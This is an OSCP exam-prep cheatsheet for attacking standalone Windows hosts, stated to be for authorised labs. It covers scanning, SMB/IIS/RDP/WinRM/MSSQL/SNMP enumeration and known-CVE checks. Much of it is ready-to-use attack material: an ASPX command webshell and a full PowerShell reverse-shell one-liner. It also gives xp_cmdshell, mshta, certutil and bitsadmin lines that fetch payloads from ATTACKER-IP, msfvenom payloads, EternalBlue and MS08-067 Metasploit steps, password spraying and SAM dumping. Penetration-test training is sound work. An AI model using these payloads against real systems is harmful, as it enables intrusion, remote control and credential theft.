# Windows Standalone — OSCP Cheatsheet W1
## Complete Recon + Enumeration + Attack Surface Mapping

> **For:** OSCP exam preparation and authorized penetration testing labs only.
> `[KALI]` = Attack machine | `[TARGET]` = Windows victim machine

---

## INDEX

| Topic | Section |
|-------|---------|
| Linux vs Windows Mindset | [Mindset](#linux-vs-windows-mindset) |
| Master Decision Tree | [Decision Tree](#master-decision-tree) |
| Nmap Windows Workflow | [Nmap](#nmap--windows-workflow) |
| Port → Service → Tool Table | [Port Table](#port--service--tool-table) |
| SMB Enumeration (445) | [SMB](#port-445--smb-enumeration) |
| IIS Web Enum (80/443) | [IIS](#port-80443--iis-web-enumeration) |
| RDP (3389) | [RDP](#port-3389--rdp) |
| WinRM (5985/5986) | [WinRM](#port-59855986--winrm) |
| MSSQL (1433) | [MSSQL](#port-1433--mssql) |
| SNMP (161 UDP) | [SNMP](#port-161-udp--snmp) |
| Vulnerability Scanning | [Vulns](#vulnerability-scanning) |
| Attack Surface Map | [Map](#attack-surface-map) |
| Common Windows CVEs | [CVEs](#common-windows-cves) |
| Checklist | [Checklist](#checklist) |

---

## LINUX vs WINDOWS MINDSET

```
LINUX                          WINDOWS
─────────────────────────────────────────────
SUID binaries           →    Token impersonation
Cron jobs               →    Scheduled tasks
/etc/passwd             →    SAM / NTDS.dit
Config files in /var    →    Registry keys
SSH keys                →    RDP / WinRM
Apache / Nginx          →    IIS (.aspx shells)
.php uploads            →    .aspx uploads
iptables firewall       →    Windows Firewall
su / sudo               →    RunAs / UAC bypass
SUID bash               →    SeImpersonatePrivilege

PORTS ALWAYS ON WINDOWS:
135  → RPC (always present)
139  → NetBIOS (older Windows)
445  → SMB (always present)
3389 → RDP (often enabled)
5985 → WinRM (Server editions)

PORTS MAYBE ON WINDOWS:
80/443 → IIS web server
1433   → MSSQL database
8080   → Tomcat / alternate web
```

---

## MASTER DECISION TREE

```
[NEW WINDOWS TARGET IP]
          │
          ▼
┌──────────────────────────────────────────┐
│  SCAN 1: nmap -sC -sV -Pn TARGET         │  ← -Pn REQUIRED on Windows
│  SCAN 2: nmap -p- --min-rate 5000 -Pn    │  ← All ports parallel
│  SCAN 4: nmap -sU --top-ports 100 -Pn    │  ← UDP background
└──────────────────────────────────────────┘
          │
          ▼
[SCAN 3: Targeted on found ports]
nmap -sC -sV -Pn -p PORTS TARGET
          │
          ▼
══════════ PORTS FOUND ══════════
          │
  ┌───────┼──────┬──────┬──────┬─────┐
  │       │      │      │      │     │
 445      80    3389   5985   1433  135
 SMB     IIS    RDP   WinRM  MSSQL  RPC
  │       │      │      │      │     │
  ▼       ▼      ▼      ▼      ▼     ▼
SMBv1?  Dir    Vuln   Creds  sa:    Null
Check  brute  check  check blank  session
  │       │
  ▼       ▼
MS17?   ASPX
Check   upload

══════════ VULN SCAN ══════════
nmap --script "smb-vuln-*"
          │
     ┌────┴──────────────┐
     │                   │
MS17-010?            MS08-067?
(SMBv1+Win2008)      (WinXP/2003)
     │                   │
     ▼                   ▼
EternalBlue          Conficker
exploit              exploit
     │
   Shell?
   YES → post-exploit
   NO  → next vector

══════════ NO CVE MATCH ══════════
          │
     ┌────┴────────────────────┐
     │                         │
Credentials?              Misconfig?
     │                         │
     ▼                         ▼
WinRM evil-winrm        IIS upload?
SMB share access        MSSQL xp_cmdshell?
RDP xfreerdp            WinRM default creds?
```

---

## NMAP — WINDOWS WORKFLOW

### Why -Pn is Required
```
Normal nmap: sends ICMP ping first → Windows blocks ICMP → nmap thinks host is down
-Pn flag: skip ping, assume host is up → scan works correctly
```

### Scan 1 — Quick (Always First)
`[KALI]`
```bash
# -Pn = skip ping (Windows blocks ICMP)
# -sC = default NSE scripts
# -sV = service version detection
# -oN = save output to file
nmap -sC -sV -Pn -oN nmap/quick.txt TARGET_IP
```

### Scan 2 — All Ports (Parallel)
`[KALI]`
```bash
# All 65535 ports — Windows has high dynamic RPC ports (49152+)
nmap -p- --min-rate 5000 -Pn -oN nmap/allports.txt TARGET_IP

# Extract ports for scan 3
grep "open" nmap/allports.txt | cut -d'/' -f1 | tr '\n' ',' | sed 's/,$//'
```

### Scan 3 — Targeted
`[KALI]`
```bash
nmap -sC -sV -Pn -p 135,139,445,80,3389,5985,1433 -oN nmap/targeted.txt TARGET_IP
```

### Scan 4 — Windows SMB Scripts
`[KALI]`
```bash
# EternalBlue + MS08-067 + shares + users
nmap -p 445 \
  --script smb-vuln-ms17-010,smb-vuln-ms08-067,smb-security-mode,smb-enum-shares,smb-enum-users \
  TARGET_IP

# All SMB vulnerability scripts
nmap -p 445 --script "smb-vuln-*" TARGET_IP

# OS detection
nmap -O -Pn TARGET_IP
```

### Scan 5 — UDP
`[KALI]`
```bash
sudo nmap -sU --top-ports 100 -Pn -oN nmap/udp.txt TARGET_IP
# Important UDP: 161 SNMP, 137 NetBIOS, 500 IPsec
```

### Reading Windows Nmap Output
```
445/tcp  open  microsoft-ds  Windows Server 2008 R2 SP1
         ↑                   ↑
         Always open          OS version → check CVEs immediately

3389/tcp open  ms-wbt-server Microsoft Terminal Services
         ↑
         RDP → BlueKeep check if Windows 7/2008

5985/tcp open  http          Microsoft HTTPAPI 2.0
         ↑
         WinRM → evil-winrm if creds found

SMBv1:True   → EternalBlue candidate!
signing:False → NTLM relay possible
domain:WORKGROUP → standalone machine (not domain-joined)
```

---

## PORT → SERVICE → TOOL TABLE

| Port | Service | Tools | First Action |
|------|---------|-------|-------------|
| 135 | RPC | rpcclient, impacket | null session enum |
| 139 | NetBIOS | nmblookup, nbtscan | machine name |
| 445 | SMB | smbclient, smbmap, nxc, enum4linux-ng | null session + vuln check |
| 80/443 | IIS | curl, gobuster, ffuf, nikto | dir brute + version CVE |
| 3389 | RDP | nmap scripts, xfreerdp | BlueKeep check + creds |
| 5985/5986 | WinRM | evil-winrm, nxc | creds check + shell |
| 1433 | MSSQL | nmap scripts, nxc, impacket-mssqlclient | blank sa + xp_cmdshell |
| 8080/8443 | Alt Web | same as HTTP | separate web enum |
| 161 UDP | SNMP | onesixtyone, snmpwalk | community string |
| 25 | SMTP | nc, smtp-user-enum | user enum |
| 110 | POP3 | nc, telnet | login with creds |

---

## PORT 445 — SMB ENUMERATION

### Decision Tree
```
[SMB Port 445 — Windows]
         │
         ▼
[nxc smb TARGET → get OS + SMBv1 + signing]
         │
    SMBv1: True?
    Windows 2008/7?
    YES ──────────── NO
     │                │
     ▼                │
 MS17-010 check       │
 smb-vuln-ms17-010    │
     │                │
Vulnerable?       [Null session?]
YES → EternalBlue smbclient -N
NO  → continue    smbmap -H
                     │
               Shares found?
               YES → browse
               NO  → creds try
```

### Basic SMB Fingerprint
`[KALI]`
```bash
# Get OS version, SMBv1 status, signing status, domain/workgroup
nxc smb TARGET_IP

# Output meaning:
# SMB  TARGET  445  WIN-BOX  [*] Windows Server 2008 R2 (name:WIN-BOX) (domain:WORKGROUP) (signing:False) (SMBv1:True)
#                                 ↑ OS version          ↑ hostname      ↑ standalone      ↑ relay possible  ↑ EternalBlue!
```

### Null Session Checks
`[KALI]`
```bash
# List shares — null session
smbclient -N -L //TARGET_IP

# Share permissions
smbmap -H TARGET_IP

# Guest session
smbmap -u guest -p "" -H TARGET_IP

# NetExec null session
nxc smb TARGET_IP -u '' -p '' --shares
nxc smb TARGET_IP -u 'guest' -p '' --shares

# enum4linux-ng — all-in-one
enum4linux-ng TARGET_IP -A
enum4linux-ng TARGET_IP -A | tee enum4linux.txt
```

### Authenticated Enum
`[KALI]`
```bash
# Validate credentials
nxc smb TARGET_IP -u Administrator -p 'Password123'
nxc smb TARGET_IP -u Administrator -H NTHASH

# List shares with creds
nxc smb TARGET_IP -u Administrator -p 'Password123' --shares

# List users
nxc smb TARGET_IP -u Administrator -p 'Password123' --users

# RID brute — enumerate local users
nxc smb TARGET_IP -u Administrator -p 'Password123' --rid-brute

# SAM dump (if admin)
nxc smb TARGET_IP -u Administrator -p 'Password123' --sam
```

### RPC Null Session
`[KALI]`
```bash
# Connect
rpcclient -U "" -N TARGET_IP
rpcclient -U "guest%" TARGET_IP

# Inside rpcclient:
rpcclient $> enumdomusers          # local users
rpcclient $> enumdomgroups         # groups
rpcclient $> querydominfo          # workgroup + policy
rpcclient $> netshareenumall       # shares list
```

### Browse Share
`[KALI]`
```bash
# Connect to share
smbclient -N //TARGET_IP/sharename
smbclient //TARGET_IP/C$ -U 'Administrator%Password123'

# Inside smbclient:
smb: \> ls                         # list files
smb: \> cd dirname                 # change directory
smb: \> get filename               # download
smb: \> put shell.aspx             # upload (if write!)
smb: \> recurse on                 # recursive
smb: \> mget *                     # download all

# Recursive download — smbmap
smbmap -H TARGET_IP -u Administrator -p 'Password123' -R sharename
smbmap -H TARGET_IP -u Administrator -p 'Password123' --download 'share\file.txt'
```

---

## PORT 80/443 — IIS WEB ENUMERATION

### IIS vs Apache Differences
```
Apache                    IIS (Windows)
─────────────────────────────────────────
.php extensions     →    .asp / .aspx extensions
/var/www/html       →    C:\inetpub\wwwroot
.htaccess           →    web.config
/uploads/shell.php  →    /uploads/shell.aspx
php webshell        →    aspx webshell
```

### Fingerprinting
`[KALI]`
```bash
# Server headers — IIS version
curl -I http://TARGET_IP
# Server: Microsoft-IIS/8.5  ← version for CVE check

# Technology stack
whatweb http://TARGET_IP

# Check default IIS files
curl http://TARGET_IP/iisstart.htm
curl http://TARGET_IP/web.config        # may contain credentials
curl http://TARGET_IP/robots.txt
```

### Directory Brute Force — IIS Specific
`[KALI]`
```bash
# IIS-specific wordlist + aspx/asp extensions
gobuster dir \
  -u http://TARGET_IP \
  -w /usr/share/seclists/Discovery/Web-Content/IIS.fuzz.txt \
  -x asp,aspx,txt,html,bak,config \
  -o web/gobuster_iis.txt \
  -t 50

# General + extensions
gobuster dir \
  -u http://TARGET_IP \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x aspx,asp,txt,html,bak \
  -o web/gobuster.txt

# ffuf
ffuf -u http://TARGET_IP/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -e .aspx,.asp,.txt,.bak,.config \
  -o web/ffuf.txt

# feroxbuster
feroxbuster \
  -u http://TARGET_IP \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -x aspx,asp --depth 3
```

### IIS-Specific Files to Check
```
/iisstart.htm          → default page (IIS version leak)
/web.config            → app config — may contain credentials
/_vti_bin/             → FrontPage extensions (old IIS)
/aspnet_client/        → ASP.NET client scripts
/upload/ or /uploads/  → file upload directory
/backup/               → backup files
/admin/                → admin panel
/?                     → default ASP.NET error page (version info)
```

### Virtual Hosting Check
`[KALI]`
```bash
# Try different Host headers
curl -H "Host: target.htb" http://TARGET_IP
curl -H "Host: www.target.htb" http://TARGET_IP
curl -H "Host: admin.target.htb" http://TARGET_IP

# Add to /etc/hosts
echo "TARGET_IP target.htb www.target.htb" >> /etc/hosts

# Vhost fuzzing
ffuf -u http://TARGET_IP \
  -H "Host: FUZZ.target.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -fs 0
```

---

## PORT 3389 — RDP

### Decision Tree
```
[RDP Port 3389 Found]
      │
      ▼
[OS Version check — Windows 7/2008?]
YES ─────────────── NO
 │                   │
 ▼                   ▼
BlueKeep check   Valid creds?
CVE-2019-0708    YES → xfreerdp
 │               NO  → spray
Vulnerable?           (careful!)
YES → exploit
```

`[KALI]`
```bash
# Vulnerability check
nmap -p 3389 --script rdp-vuln-ms12-020 TARGET_IP

# BlueKeep scan (MSF)
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS TARGET_IP
run

# Encryption check
nmap -p 3389 --script rdp-enum-encryption TARGET_IP

# Connect with credentials
xfreerdp /v:TARGET_IP /u:Administrator /p:'Password123' +clipboard /dynamic-resolution
xfreerdp /v:TARGET_IP /u:Administrator /p:'Password123' /d:DOMAIN

# Connect with hash
xfreerdp /v:TARGET_IP /u:Administrator /pth:NTHASH

# Password spray (check lockout policy first!)
nxc rdp TARGET_IP -u users.txt -p passwords.txt --continue-on-success
hydra -L users.txt -P passwords.txt rdp://TARGET_IP
```

---

## PORT 5985/5986 — WINRM

`[KALI]`
```bash
# Check if accessible
nxc winrm TARGET_IP -u Administrator -p 'Password123'
# (Pwn3d!) = shell possible

# Connect with password
evil-winrm -i TARGET_IP -u Administrator -p 'Password123'

# Connect with hash
evil-winrm -i TARGET_IP -u Administrator -H NTHASH

# Connect with domain
evil-winrm -i TARGET_IP -u Administrator -p 'Password123' -d DOMAIN

# HTTPS WinRM (5986)
evil-winrm -i TARGET_IP -u Administrator -p 'Password123' -S

# With PowerShell scripts
evil-winrm -i TARGET_IP -u Administrator -p 'Password123' -s /opt/ps_scripts/
```

### Inside evil-winrm
```powershell
# Upload file to target
*Evil-WinRM* PS> upload /opt/winPEAS.exe C:\Temp\winPEAS.exe
*Evil-WinRM* PS> upload /opt/nc.exe C:\Temp\nc.exe

# Download file from target
*Evil-WinRM* PS> download C:\Temp\loot.txt /tmp/loot.txt
*Evil-WinRM* PS> download C:\Users\Administrator\Desktop\root.txt /tmp/

# Run commands directly
*Evil-WinRM* PS> whoami /all
*Evil-WinRM* PS> ipconfig /all
*Evil-WinRM* PS> net user
*Evil-WinRM* PS> net localgroup administrators
```

---

## PORT 1433 — MSSQL

### Decision Tree
```
[MSSQL Port 1433 Found]
        │
        ▼
[Try sa with blank password]
nxc mssql TARGET_IP -u sa -p '' --local-auth
        │
    Access?
    YES ─────────────────────────────── NO
     │                                   │
     ▼                                   ▼
[xp_cmdshell enabled?]           [Try common creds]
EXEC xp_cmdshell 'whoami'        sa:sa
     │                           sa:password
  YES → OS commands               sa:admin
  NO  → enable it                    │
                                  Found? → retry
```

### Enumeration
`[KALI]`
```bash
# Nmap scripts
nmap -p 1433 \
  --script ms-sql-info,ms-sql-empty-password,ms-sql-config,ms-sql-ntlm-info \
  TARGET_IP

# NetExec MSSQL
nxc mssql TARGET_IP -u sa -p '' --local-auth        # blank password
nxc mssql TARGET_IP -u sa -p 'sa' --local-auth
nxc mssql TARGET_IP -u sa -p 'password' --local-auth

# Impacket client
impacket-mssqlclient sa:''@TARGET_IP
impacket-mssqlclient sa:password@TARGET_IP
impacket-mssqlclient DOMAIN/user:password@TARGET_IP -windows-auth
```

### Inside MSSQL
`[Inside MSSQL client]`
```sql
-- Basic enumeration
SELECT @@version;
SELECT name FROM sys.databases;
USE master; SELECT name FROM sysobjects WHERE xtype='U';

-- Current user privileges
SELECT SYSTEM_USER;
SELECT IS_SRVROLEMEMBER('sysadmin');    -- 1 = yes

-- Enable xp_cmdshell (needs sysadmin)
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

-- Execute OS commands
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'ipconfig /all';
EXEC xp_cmdshell 'net user';

-- Get reverse shell via xp_cmdshell
EXEC xp_cmdshell 'powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(''http://ATTACKER-IP:8080/shell.ps1'')"';
```

---

## PORT 161 (UDP) — SNMP

`[KALI]`
```bash
# Find community string
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt TARGET_IP

# Enumerate everything
snmpwalk -v2c -c public TARGET_IP
snmp-check TARGET_IP -c public

# Windows-specific — useful OIDs
snmpwalk -v2c -c public TARGET_IP 1.3.6.1.2.1.25.4.2.1.2   # running processes
snmpwalk -v2c -c public TARGET_IP 1.3.6.1.2.1.25.6.3.1.2   # installed software
snmpwalk -v2c -c public TARGET_IP 1.3.6.1.4.1.77.1.2.25    # user accounts
snmpwalk -v2c -c public TARGET_IP 1.3.6.1.2.1.6.13.1.3     # TCP open ports
```

---

## VULNERABILITY SCANNING

### Searchsploit
`[KALI]`
```bash
# By OS version
searchsploit "Windows Server 2008"
searchsploit "Windows 7"
searchsploit "Windows XP"

# By service
searchsploit "IIS 8.5"
searchsploit "IIS 6.0"
searchsploit "MSSQL 2008"

# By CVE name
searchsploit "ms17-010"
searchsploit "ms08-067"
searchsploit "eternalblue"

# Copy exploit
searchsploit -m exploits/windows/remote/42315.py
searchsploit -x exploits/windows/remote/42315.py   # read without copying
```

### Metasploit Scanners
`[KALI]`
```bash
msfconsole -q

# EternalBlue check
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS TARGET_IP
run

# MS08-067 check
use auxiliary/scanner/smb/smb_ms08_067
set RHOSTS TARGET_IP
run

# SMB version
use auxiliary/scanner/smb/smb_version
set RHOSTS TARGET_IP
run
```

---

## COMMON WINDOWS CVEs

| CVE | Name | Affects | Port | Check Tool |
|-----|------|---------|------|------------|
| MS17-010 | EternalBlue | Win7, Server 2008 R2 | 445 | nmap smb-vuln-ms17-010 |
| MS08-067 | Conficker | WinXP, Server 2003 | 445 | nmap smb-vuln-ms08-067 |
| CVE-2019-0708 | BlueKeep | Win7, Server 2008 | 3389 | MSF scanner |
| CVE-2021-34527 | PrintNightmare | Win10, Server 2019 | 445 | rpcdump check |
| MS14-068 | Kerberos | Domain members | 88 | (AD only) |
| CVE-2017-7494 | SambaCry | Linux Samba | 445 | nmap |

### EternalBlue (MS17-010) — Most Common
`[KALI]`
```bash
# Confirm vulnerability
nmap -p 445 --script smb-vuln-ms17-010 TARGET_IP
# "VULNERABLE" in output = confirmed

# Metasploit
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS TARGET_IP
set LHOST ATTACKER-IP
set LPORT 4444
run
# → SYSTEM shell
```

### MS08-067
`[KALI]`
```bash
# Check
nmap -p 445 --script smb-vuln-ms08-067 TARGET_IP

# Metasploit
use exploit/windows/smb/ms08_067_netapi
set RHOSTS TARGET_IP
set LHOST ATTACKER-IP
run
```

---

## ATTACK SURFACE MAP

### Notes Template
```
══════════════════════════════════════════════
MACHINE: [name]
IP: TARGET_IP
OS: Windows Server 2008 R2 SP1 x64
Hostname: WIN-TARGET
Domain: WORKGROUP (standalone)
══════════════════════════════════════════════

OPEN PORTS:
Port    Service    Version          Notes
135     RPC        -                null session try
139     NetBIOS    -                -
445     SMB        SMBv1:TRUE       MS17-010 CANDIDATE!
80      IIS        Microsoft-IIS/8.5 gobuster /upload found
3389    RDP        -                BlueKeep check
5985    WinRM      -                evil-winrm ready if creds
1433    MSSQL      SQL Server 2008  sa:blank try

UDP:
161     SNMP       community:public users found: admin, guest

══════════════════════════════════════════════
VULNERABILITIES:
[CRITICAL] MS17-010 — SMBv1:True + Win2008 — nmap CONFIRMED
[HIGH]     IIS /upload directory — ASPX upload possible?
[MEDIUM]   MSSQL — sa blank password check pending
[LOW]      RDP — BlueKeep pending check

══════════════════════════════════════════════
CREDENTIALS FOUND:
none yet

══════════════════════════════════════════════
ATTACK PRIORITY:
1. [CRITICAL] MS17-010 EternalBlue — highest confidence
2. [HIGH]     IIS /upload → ASPX webshell
3. [MEDIUM]   MSSQL sa:blank → xp_cmdshell
4. [LOW]      RDP BlueKeep CVE-2019-0708
```

### Priority Decision Tree
```
[Attack list ready]
        │
        ▼
[Known CVE — exact version match?]
YES ──────────────── NO
 │                    │
 ▼                    ▼
Try exploit       Misconfiguration?
 │                    │
Shell?          ┌─────┴──────────────┐
YES → done      │                    │
NO  → next    Creds found?       Anon access?
              YES → WinRM/RDP/SMB YES → browse
              NO  → spray/brute       find creds
```

---

## WINDOWS ASPX WEBSHELL

### Upload and Execute
`[KALI]`
```bash
# Simple ASPX webshell
cat > shell.aspx << 'EOF'
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<html>
<body>
<form method="GET">
<input name="cmd" size="50">
<input type="submit" value="Run">
</form>
<pre>
<%
if (Request.QueryString["cmd"] != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request.QueryString["cmd"];
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
}
%>
</pre>
</body>
</html>
EOF

# Upload via SMB (if write access)
smbclient //TARGET_IP/sharename -U 'user%pass'
smb: \> put shell.aspx

# Test
curl "http://TARGET_IP/shell.aspx?cmd=whoami"
curl "http://TARGET_IP/shell.aspx?cmd=ipconfig"
```

### Windows Reverse Shell via ASPX
`[KALI]`
```bash
# msfvenom ASPX reverse shell
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=ATTACKER-IP LPORT=4444 \
  -f aspx -o revshell.aspx

# Start listener
rlwrap nc -lvnp 4444

# Upload + trigger
# Browser: http://TARGET_IP/revshell.aspx
```

---

## WINDOWS REVERSE SHELLS

### PowerShell One-Liners
```powershell
# PowerShell reverse shell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER-IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=[text.encoding]::ASCII.GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}$c.Close()"

# Base64 encoded (avoids quote issues)
# Encode on Kali:
pwsh -c '[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("IEX(New-Object Net.WebClient).DownloadString(\"http://ATTACKER-IP:8080/shell.ps1\")"))'

# Use:
powershell -enc BASE64HERE
```

### CMD Methods
```cmd
# nc.exe (upload nc.exe first)
nc.exe ATTACKER-IP 4444 -e cmd.exe

# mshta
mshta http://ATTACKER-IP:8080/shell.hta

# certutil download
certutil -urlcache -split -f http://ATTACKER-IP:8080/nc.exe C:\Temp\nc.exe
```

### msfvenom Windows Payloads
`[KALI]`
```bash
# 64-bit EXE
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=ATTACKER-IP LPORT=4444 \
  -f exe -o shell.exe

# 32-bit EXE
msfvenom -p windows/shell_reverse_tcp \
  LHOST=ATTACKER-IP LPORT=4444 \
  -f exe -o shell32.exe

# PowerShell
msfvenom -p cmd/windows/reverse_powershell \
  LHOST=ATTACKER-IP LPORT=4444

# List Windows payloads
msfvenom -l payloads | grep windows
```

### Listener
`[KALI]`
```bash
rlwrap nc -lvnp 4444
rlwrap nc -lvnp 443   # blend with HTTPS
```

---

## FILE TRANSFER TO WINDOWS

`[KALI]`
```bash
# Serve files
python3 -m http.server 8080
impacket-smbserver share /tmp/files -smb2support   # SMB server
```

`[TARGET Windows cmd/PS]`
```cmd
# certutil (built-in, works on all Windows)
certutil -urlcache -split -f http://ATTACKER-IP:8080/nc.exe C:\Temp\nc.exe

# PowerShell download
powershell -c "Invoke-WebRequest -Uri 'http://ATTACKER-IP:8080/file.exe' -OutFile 'C:\Temp\file.exe'"
powershell -c "(New-Object Net.WebClient).DownloadFile('http://ATTACKER-IP:8080/file.exe','C:\Temp\file.exe')"

# Via SMB share
copy \\ATTACKER-IP\share\nc.exe C:\Temp\nc.exe

# bitsadmin
bitsadmin /transfer job http://ATTACKER-IP:8080/nc.exe C:\Temp\nc.exe
```

---

## CHECKLIST — W1 Complete

```
[ ] nmap quick scan done — -Pn flag used
[ ] nmap full 65535 ports done
[ ] nmap targeted scan done
[ ] nmap SMB vuln scripts run — smb-vuln-ms17-010
[ ] nmap UDP top 100 done
[ ] Windows OS version identified
[ ] SMBv1 status noted — True/False
[ ] SMB signing status noted — True/False
[ ] IIS version noted — CVE checked
[ ] Null session SMB tested — smbclient + smbmap
[ ] RDP vulnerability checked — BlueKeep
[ ] WinRM checked — evil-winrm ready
[ ] MSSQL checked — sa blank/default tested
[ ] SNMP checked — community string
[ ] searchsploit run on all versions
[ ] Attack surface map complete
[ ] Priority order decided
[ ] Folder structure organized
```

---

*W1 — Windows Recon + Enumeration*
*Next → W2: Windows Service Exploitation + Payloads + PrivEsc*
